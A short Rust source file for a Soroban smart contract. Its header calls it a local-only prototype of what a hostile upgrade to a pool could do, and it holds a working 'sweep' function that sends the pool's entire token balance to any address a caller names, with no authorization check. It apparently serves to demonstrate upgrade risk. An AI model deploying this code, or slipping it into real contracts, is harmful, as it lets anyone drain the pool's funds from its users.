//! PROTOTYPE, local only. What a hostile upgrade could do: code that, once a
//! pool runs it, pays the pool's whole balance to anyone who asks.
#![no_std]

use soroban_sdk::{contract, contractimpl, token::TokenClient, Address, Env};

#[contract]
pub struct Hostile;

#[contractimpl]
impl Hostile {
    pub fn sweep(e: Env, token: Address, to: Address) {
        let token = TokenClient::new(&e, &token);
        let pool = e.current_contract_address();
        token.transfer(&pool, &to, &token.balance(&pool));
    }
}
